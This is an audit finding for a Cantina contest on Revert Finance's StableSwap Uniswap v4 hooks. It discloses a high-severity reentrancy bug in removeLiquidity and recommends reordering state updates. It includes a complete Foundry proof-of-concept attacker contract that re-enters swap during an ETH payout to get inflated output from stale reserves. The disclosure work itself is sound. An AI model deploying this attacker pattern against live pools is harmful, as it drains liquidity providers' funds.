# Revert Finance — StableSwap Hooks Security Audit Findings

## Contest Metadata

| Property | Detail |
|:---------|:-------|
| **Contest** | Revert Finance — StableSwap Hooks |
| **Protocol** | Uniswap v4 hook implementing Curve-style StableSwap AMM behavior |
| **Platform** | Cantina |
| **Duration** | Apr 30, 2026 → May 7, 2026 |
| **Contest Link** | [cantina.xyz/code/e55ee7b9...](https://cantina.xyz/code/e55ee7b9-6c99-42f8-8338-39f3dd134ef3/overview) |

---

## Finding Summary

| ID | Title | Severity |
|:--:|:------|:--------:|
| [H-1](#h-1-cross-function-reentrancy-during-removeliquidity-enables-stale-reserves-swap-pricing) | Cross-Function Reentrancy During `removeLiquidity` Enables Stale-Reserves Swap Pricing | 🔴 High |

---

## [H-1] Cross-Function Reentrancy During `removeLiquidity` Enables Stale-Reserves Swap Pricing

### Finding Metadata

| Property | Detail |
|:---------|:-------|
| **Severity** | 🔴 High |
| **Category** | Cross-Function Reentrancy — Checks-Effects-Interactions (CEI) Violation |
| **Contracts** | `src/Liquidity.sol`, `src/Swap.sol` |
| **Root Violation** | `reserves[i] -= amounts[i]` is applied **after** `poolManager.take()` in the removal flow |

---

### Summary

`removeLiquidity` violates the Checks-Effects-Interactions (CEI) pattern: it calls `poolManager.take(currency, sender, amount)` — which for native ETH performs a low-level ETH transfer to `sender` — **before** decrementing `reserves[i]`. If `sender` is a contract, its `receive()` executes while the PoolManager is still in the outer `unlockCallback`. Because `swap` is permitted within an unlocked PoolManager, an attacker can insert a swap during this window that is priced against the pre-withdrawal `reserves[]` state. The pool prices the swap as if the withdrawn liquidity is still present, producing inflated output for the attacker and leaving the pool with fewer output-currency reserves than any legitimately ordered operation would allow.

---

### Vulnerability Details

#### Background: Uniswap v4 Flash Accounting

In Uniswap v4, all pool mutations occur within a `poolManager.unlock()` callback. The PoolManager enforces an `onlyWhenUnlocked` guard on `swap`, `burn`, `take`, and `settle`. Critically, **the PoolManager remains unlocked for the entire duration of the outer `unlockCallback`** — including any external calls made within it. This means that any contract that receives an ETH transfer during a `take()` call can immediately call `poolManager.swap()` without needing to initiate a new `unlock()`.

#### Root Cause

`_handleRemoveLiquidityCallback` in `src/Liquidity.sol` processes each currency leg in this order:

```solidity
// src/Liquidity.sol — CEI VIOLATION ❌
poolManager.burn(address(this), currency.toId(), amounts[i]);

// ❌ External interaction fires BEFORE effect is written.
//    For native ETH, this is a low-level `.call{value}(...)` to `sender`.
//    If `sender` is a contract, `receive()` executes here.
poolManager.take(currency, sender, amounts[i]);

// ❌ Effect is written AFTER the external interaction.
//    During the `receive()` window above, `reserves[i]` still holds the pre-withdrawal value.
reserves[i] -= amounts[i];
```

#### The Stale-Reserves Window

While `reserves[i]` has not yet been decremented, the swap pricing function in `src/Swap.sol` reads it unconditionally:

```solidity
// src/Swap.sol — reads hook storage reserves[]
for (uint256 i = 0; i < currenciesLength; ++i) {
    // ← Reads reserves[] from storage; reflects pre-withdrawal amounts during the ETH take window
    ctx.scaledReserves[i] = StableSwapMath.scaleTo(reserves[i], _getRate(i));
}
// ← Invariant computed from stale state; swap output priced as if withdrawn liquidity still exists
ctx.invariant = StableSwapMath.getInvariant(ctx.scaledReserves, ctx.amp);
```

A StableSwap pool with inflated reserves returns a higher output for any given exact-in swap amount. The attacker therefore executes a swap that the pricing function believes is happening against a deeper pool than actually exists.

#### Execution Trace

```
attacker.removeLiquidity(shares)
  └─► poolManager.unlock(data)
        └─► _handleRemoveLiquidityCallback()
              │
              ├─► poolManager.burn(hook, currency.toId(), amount)    // burn internal position
              │
              ├─► poolManager.take(nativeEth, attacker, ethAmount)   // ← ETH low-level call
              │     └─► attacker.receive()                            // ← REENTRANCY ENTRY
              │           │
              │           ├─► poolManager.swap(...)                   // swap is permitted (PM still unlocked)
              │           │     └─► beforeSwap → reads reserves[]     // ← STALE (pre-withdrawal)
              │           │     └─► returns inflated output           // attacker profits
              │           │
              │           ├─► poolManager.settle{value: swapIn}()    // settle ETH input for swap
              │           └─► poolManager.take(tokenCurrency, ...)   // take inflated token output
              │
              └─► reserves[0] -= ethAmount                            // ← effect applied too late
```

---

### Impact

**Severity: HIGH**

- **Swap Mispricing** — Any swap executed during the ETH payout window is priced against pre-withdrawal reserves. StableSwap invariant math produces higher output the larger the apparent reserves; the attacker exploits this to receive more token output per unit of ETH input than any honest post-withdrawal swap would yield.
- **Direct LP Loss** — The pool pays out more output tokens than the post-withdrawal AMM state permits. For every successful reentrant swap, honest LPs collectively subsidize the difference between fair post-withdrawal output and the inflated reentrant output.
- **Proof-Verified** — The PoC below demonstrates, using Foundry snapshots, that `reentrantAmountOut > baselineAmountOut` and `reentrantTokenReserveAfterSwap < baselineTokenReserveAfterSwap` for an identical exact-in swap amount — quantifying the per-transaction harm.
- **No Privileged Access Required** — Any contract that holds LP shares in a native ETH pool can execute this attack by calling `removeLiquidity` with itself as the recipient.

---

### Likelihood

**Likelihood: HIGH**

- The vulnerable path requires only: (1) a native ETH pool exists, and (2) the liquidity remover is a contract (or uses a contract wrapper). Both conditions are natural outcomes of normal DeFi usage — routers, aggregators, and smart wallet integrations frequently hold LP shares and receive ETH payouts.
- No governance approval, privilege escalation, or oracle manipulation is required.
- The attack is self-funding: the attacker uses a portion of the ETH received from their own withdrawal to fund the reentrant swap, requiring no external capital.
- The window exists on every `removeLiquidity` call to a native ETH pool and cannot be closed by the user or LP — only a contract fix eliminates it.

---

### Proof of Concept

#### Architecture

The PoC consists of two contracts:

| Contract | Role |
|:---------|:-----|
| `RemoveLiquidityReentrancyAttacker` | Attacker contract. Acts as LP, calls `removeLiquidity`, and inserts a swap in `receive()` during the ETH payout. Also provides a `executeSwapExactInAfter` baseline for fair comparison. |
| `StableSwapHooksRemoveLiquidityReentrancyStaleReservesPoCTest` | Foundry test. Seeds the pool, runs the reentrant attack and the baseline using `vm.snapshot` / `vm.revertTo`, then compares outputs and reserve states. |

#### Key Assertions

| Assertion | Meaning |
|:----------|:--------|
| `reentrantAmountOut > baselineAmountOut` | Attacker received more tokens for the same ETH input — stale reserves produced a better price. |
| `reentrantTokenReserveAfterSwap < baselineTokenReserveAfterSwap` | Pool holds fewer tokens after the reentrant swap than after the honest post-withdrawal swap — LPs are worse off. |

```
Run: forge test --match-test test_poc_removeLiquidity_reenterSwapPricedWithStaleReserves -vv
```

```solidity
// SPDX-License-Identifier: BUSL-1.1
pragma solidity 0.8.30;

import { Test }        from "forge-std/Test.sol";
import { IERC20 }      from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import { SafeERC20 }   from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";

import { Currency }        from "@uniswap/v4-core/src/types/Currency.sol";
import { PoolKey }         from "@uniswap/v4-core/src/types/PoolKey.sol";
import { IHooks }          from "@uniswap/v4-core/src/interfaces/IHooks.sol";
import { IPoolManager }    from "@uniswap/v4-core/src/interfaces/IPoolManager.sol";
import { SwapParams }      from "@uniswap/v4-core/src/types/PoolOperation.sol";
import { BalanceDelta }    from "@uniswap/v4-core/src/types/BalanceDelta.sol";
import { IUnlockCallback } from "@uniswap/v4-core/src/interfaces/callback/IUnlockCallback.sol";
import { TickMath }        from "@uniswap/v4-core/src/libraries/TickMath.sol";

import { Base }                             from "src/Base.sol";
import { StableSwapHooks }                  from "src/StableSwapHooks.sol";
import { StableSwapHooksFactoryHarness }    from "test/testUtils/StableSwapHooksFactoryHarness.sol";
import { ExternalContractsDeployer }        from "test/testUtils/ExternalContractsDeployer.sol";
import { MockERC20 }                        from "test/scenarios/mocks/MockERC20.sol";

// ═══════════════════════════════════════════════════════════════════════════════
// ATTACKER CONTRACT
//
// Dual-purpose contract that:
//   (1) Acts as an LP — calls addLiquidity so it can trigger ETH payout
//   (2) Executes reentrant swap in receive() during the ETH take window
//   (3) Provides executeSwapExactInAfter() for a like-for-like baseline comparison
// ═══════════════════════════════════════════════════════════════════════════════

contract RemoveLiquidityReentrancyAttacker is IUnlockCallback {
    using SafeERC20 for IERC20;

    error NotPoolManager();

    StableSwapHooks internal immutable hooks;
    IPoolManager    internal immutable poolManager;
    Currency        internal immutable nativeEth;
    Currency        internal immutable tokenCurrency;
    uint24          internal immutable poolFee;
    int24           internal immutable tickSpacing;

    bool    internal doReenter;
    uint256 internal reenterAmountIn;
    uint256 internal lastSwapAmountOut;

    struct SwapCallbackData {
        uint256 amountIn;
    }

    constructor(
        StableSwapHooks _hooks,
        IPoolManager    _poolManager,
        Currency        _nativeEth,
        Currency        _tokenCurrency,
        uint24          _poolFee,
        int24           _tickSpacing
    ) {
        hooks         = _hooks;
        poolManager   = _poolManager;
        nativeEth     = _nativeEth;
        tokenCurrency = _tokenCurrency;
        poolFee       = _poolFee;
        tickSpacing   = _tickSpacing;

        IERC20(Currency.unwrap(_tokenCurrency)).forceApprove(address(_hooks), type(uint256).max);
    }

    function addLiquidity(uint256 ethAmount, uint256 tokenAmount) external {
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = ethAmount;
        amounts[1] = tokenAmount;
        hooks.addLiquidity{value: ethAmount}(amounts, new uint256[](2), 0);
    }

    function setReenter(bool _doReenter, uint256 _amountIn) external {
        doReenter         = _doReenter;
        reenterAmountIn   = _amountIn;
        lastSwapAmountOut = 0;
    }

    function attackRemoveLiquidity(uint256 shares) external {
        hooks.removeLiquidity(shares, new uint256[](2));
    }

    /// @notice Baseline: executes the same swap as the reentrant path, but AFTER withdrawal completes.
    ///         Uses poolManager.unlock + unlockCallback to mirror the exact settlement logic.
    function executeSwapExactInAfter(uint256 amountIn) external returns (uint256 amountOut) {
        return abi.decode(
            poolManager.unlock(abi.encode(SwapCallbackData({ amountIn: amountIn }))),
            (uint256)
        );
    }

    function getLastSwapAmountOut() external view returns (uint256) {
        return lastSwapAmountOut;
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        if (msg.sender != address(poolManager)) revert NotPoolManager();
        SwapCallbackData memory decoded = abi.decode(data, (SwapCallbackData));
        uint256 amountOut = _swapExactInEthToToken(decoded.amountIn);
        return abi.encode(amountOut);
    }

    /// @notice Reentrancy entry point.
    ///         Fires during poolManager.take(nativeEth, address(this), ...) inside removeLiquidity.
    ///         At this point: reserves[] have NOT been decremented — stale state is visible to swap pricing.
    receive() external payable {
        if (!doReenter) return;
        doReenter = false; // prevent recursive reentry

        uint256 amountIn = reenterAmountIn;
        require(msg.value >= amountIn, "insufficient ETH for reentrant swap");

        // poolManager is still unlocked (we are inside the outer unlockCallback)
        // → swap() passes onlyWhenUnlocked and executes against STALE reserves[]
        _swapExactInEthToToken(amountIn);
    }

    /// @dev Core swap logic — called both from receive() (reentrant) and unlockCallback() (baseline).
    function _swapExactInEthToToken(uint256 amountIn) private returns (uint256 amountOut) {
        PoolKey memory poolKey = PoolKey({
            currency0:   nativeEth,
            currency1:   tokenCurrency,
            fee:         poolFee,
            tickSpacing: tickSpacing,
            hooks:       IHooks(address(hooks))
        });

        // Execute ETH → token swap (zeroForOne = ETH is currency0)
        BalanceDelta delta = poolManager.swap(
            poolKey,
            SwapParams({
                zeroForOne:        true,
                amountSpecified:   -int256(amountIn),
                sqrtPriceLimitX96: TickMath.MIN_SQRT_PRICE + 1
            }),
            bytes("")
        );

        int256 inputDelta  = int256(delta.amount0());
        int256 outputDelta = int256(delta.amount1());

        // Settle ETH input
        if (inputDelta < 0) {
            poolManager.settle{value: uint256(-inputDelta)}();
        }

        // Take token output
        if (outputDelta > 0) {
            amountOut         = uint256(outputDelta);
            lastSwapAmountOut = amountOut;
            poolManager.take(tokenCurrency, address(this), amountOut);
        }
    }
}

// ═══════════════════════════════════════════════════════════════════════════════
// TEST CONTRACT
// ═══════════════════════════════════════════════════════════════════════════════

contract StableSwapHooksRemoveLiquidityReentrancyStaleReservesPoCTest is ExternalContractsDeployer {
    using SafeERC20 for IERC20;

    uint256 internal constant LP_FEE_PERCENTAGE = 300;
    uint256 internal constant AMP               = 100;

    StableSwapHooksFactoryHarness internal factory;
    StableSwapHooks                internal hooks;
    MockERC20                      internal token;

    Currency internal nativeEth;
    Currency internal tokenCurrency;

    address internal admin;
    address internal liquidityProvider;
    address internal swapper;

    function setUp() public override {
        super.setUp();

        nativeEth     = Currency.wrap(address(0));
        token         = new MockERC20("Mock Token", "MOCK", 18);
        tokenCurrency = Currency.wrap(address(token));

        admin             = makeAddr("admin");
        liquidityProvider = makeAddr("liquidityProvider");
        swapper           = makeAddr("swapper");

        factory = new StableSwapHooksFactoryHarness(
            IPoolManager(poolManager),
            admin,
            makeAddr("protocolFeeCollector"),
            makeAddr("hookFeeCollector"),
            keccak256(type(StableSwapHooks).creationCode)
        );

        _deployHooks();
        _seedPoolLiquidity();
        _seedSwapperFunds();
    }

    // ─────────────────────────────────────────────────────────────────────────
    // Core PoC Test
    //
    // Demonstrates that:
    //   (1) reentrantAmountOut > baselineAmountOut           → attacker profits from stale pricing
    //   (2) reentrantTokenReserveAfterSwap <
    //       baselineTokenReserveAfterSwap                    → pool holds fewer tokens (LP loss)
    //
    // Uses vm.snapshot / vm.revertTo to compare identical initial states.
    // ─────────────────────────────────────────────────────────────────────────

    function test_poc_removeLiquidity_reenterSwapPricedWithStaleReserves() external {

        // ── Step 1: Attacker becomes an LP ────────────────────────────────────
        RemoveLiquidityReentrancyAttacker attacker = new RemoveLiquidityReentrancyAttacker(
            hooks,
            IPoolManager(poolManager),
            nativeEth,
            tokenCurrency,
            uint24(LP_FEE_PERCENTAGE),
            hooks.TICK_SPACING()
        );

        uint256 attackerEthDeposit   = 1_000 ether;
        uint256 attackerTokenDeposit = 1_000 ether;
        vm.deal(address(attacker), attackerEthDeposit);
        token.mint(address(attacker), attackerTokenDeposit);
        attacker.addLiquidity(attackerEthDeposit, attackerTokenDeposit);

        // ── Step 2: Determine removal size and swap amount ────────────────────
        uint256 lpBalance     = hooks.balanceOf(address(attacker));
        uint256 sharesToRemove = lpBalance / 2;

        uint256[] memory quotedAmounts  = hooks.quoteRemoveLiquidity(sharesToRemove);
        uint256   expectedEthPayout     = quotedAmounts[0];

        // Swap is funded from the ETH received in receive() — no external capital needed
        uint256 swapEthIn = expectedEthPayout / 2;
        assertGt(swapEthIn, 0, "sanity: swap amount must be nonzero");

        // ── Step 3: Snapshot the state before any attack ──────────────────────
        uint256 snap = vm.snapshot();

        // ── Step 4: BASELINE — remove liquidity, THEN swap (no reentrancy) ────
        attacker.setReenter(false, 0);
        attacker.attackRemoveLiquidity(sharesToRemove);

        uint256 baselineTokenReserveAfterWithdraw = hooks.reserves(1);
        uint256 baselineAmountOut                 = attacker.executeSwapExactInAfter(swapEthIn);
        uint256 baselineTokenReserveAfterSwap     = hooks.reserves(1);

        // ── Step 5: Restore to snapshot (same starting state for reentrant run) ─
        vm.revertTo(snap);

        // ── Step 6: REENTRANT — swap executes during ETH payout (stale reserves) ─
        attacker.setReenter(true, swapEthIn);
        attacker.attackRemoveLiquidity(sharesToRemove);

        uint256 reentrantAmountOut             = attacker.getLastSwapAmountOut();
        uint256 reentrantTokenReserveAfterSwap = hooks.reserves(1);

        // ── Step 7: Assertions ────────────────────────────────────────────────

        // ⚠️ CRITICAL: Reentrant swap produced more token output than the honest post-withdrawal swap.
        //    Stale reserves made the pool appear deeper → better pricing for the attacker.
        assertGt(
            reentrantAmountOut,
            baselineAmountOut,
            "FAIL: reentrant swap output should exceed baseline — stale reserves inflate output"
        );

        // ⚠️ CRITICAL: Pool holds fewer tokens after the reentrant swap than after the honest swap.
        //    The delta represents LP losses that cannot be recovered without a separate liquidity injection.
        assertLt(
            reentrantTokenReserveAfterSwap,
            baselineTokenReserveAfterSwap,
            "FAIL: pool token reserves should be lower after stale-priced reentrant swap"
        );

        // Sanity: honest swap must itself reduce token reserves vs. post-withdrawal baseline
        assertLt(
            baselineTokenReserveAfterSwap,
            baselineTokenReserveAfterWithdraw,
            "sanity: baseline swap must reduce token reserves"
        );
    }

    // ─────────────────────────────────────────────────────────────────────────
    // Helpers
    // ─────────────────────────────────────────────────────────────────────────

    function _deployHooks() private {
        Currency[] memory currencies = new Currency[](2);
        currencies[0] = nativeEth;
        currencies[1] = tokenCurrency;

        Base.RateOracleConfig[] memory rateOracles = new Base.RateOracleConfig[](2);
        rateOracles[0] = Base.RateOracleConfig({ oracle: address(0), selector: bytes4(0) });
        rateOracles[1] = Base.RateOracleConfig({ oracle: address(0), selector: bytes4(0) });

        bytes memory code = type(StableSwapHooks).creationCode;
        (, bytes32 salt)  = factory.mineSalt(currencies, rateOracles, LP_FEE_PERCENTAGE, AMP, code);
        hooks = StableSwapHooks(
            factory.deploy(currencies, rateOracles, LP_FEE_PERCENTAGE, AMP, salt, code)
        );
    }

    function _seedPoolLiquidity() private {
        liquidityProvider = makeAddr("liquidityProvider-seed");
        uint256 ethLiquidity   = 50_000 ether;
        uint256 tokenLiquidity = 50_000 ether;

        vm.deal(liquidityProvider, ethLiquidity);
        token.mint(liquidityProvider, tokenLiquidity);

        vm.startPrank(liquidityProvider);
        IERC20(address(token)).forceApprove(address(hooks), type(uint256).max);
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = ethLiquidity;
        amounts[1] = tokenLiquidity;
        hooks.addLiquidity{value: ethLiquidity}(amounts, new uint256[](2), 0);
        vm.stopPrank();
    }

    function _seedSwapperFunds() private {
        vm.deal(swapper, 10_000 ether);
        token.mint(swapper, 10_000 ether);

        vm.startPrank(swapper);
        IERC20(address(token)).forceApprove(address(permit2), type(uint256).max);
        permit2.approve(address(token), address(universalRouter), type(uint160).max, type(uint48).max);
        vm.stopPrank();
    }
}
```

**Expected Test Output:**

| Assertion | Result |
|:----------|:------:|
| `reentrantAmountOut > baselineAmountOut` | ✅ |
| `reentrantTokenReserveAfterSwap < baselineTokenReserveAfterSwap` | ✅ |
| `baselineTokenReserveAfterSwap < baselineTokenReserveAfterWithdraw` | ✅ |

---

### Recommended Mitigation

#### Primary Fix — Apply Effects Before Interactions (CEI)

Reorder the operations in `src/Liquidity.sol` so `reserves[i]` is decremented **before** `poolManager.take()` fires the external ETH call. If `take` subsequently reverts, the entire transaction rolls back and storage is restored atomically — no data consistency risk.

```solidity
// src/Liquidity.sol — BEFORE (CEI violated) ❌
poolManager.burn(address(this), currency.toId(), amounts[i]);
poolManager.take(currency, sender, amounts[i]);   // external call before effect
reserves[i] -= amounts[i];                         // effect after interaction

// src/Liquidity.sol — AFTER (CEI correct) ✅
poolManager.burn(address(this), currency.toId(), amounts[i]);
reserves[i] -= amounts[i];                         // ✅ effect written first
poolManager.take(currency, sender, amounts[i]);   // ✅ interaction after effect
```

With this ordering, any swap executed during the ETH payout window reads the post-withdrawal `reserves[]` state and is priced correctly.

#### Optional Hardening

If the protocol design permits, apply one or both of the following additional defenses:

- **Reentrancy guard on `unlockCallback`** — prevents reentrant entry into any hook-owned callback handler during an active unlock, regardless of call source.
- **Reject swaps during liquidity removal** — set a transient flag at the start of `_handleRemoveLiquidityCallback` and check it in `beforeSwap`, reverting if a removal is in progress. This eliminates the cross-function reentrancy surface entirely at the cost of disallowing atomic remove-and-swap compositions.

---

*Finding by **LØrdRevert** | Revert Finance — StableSwap Hooks Contest · Cantina · April–May 2026*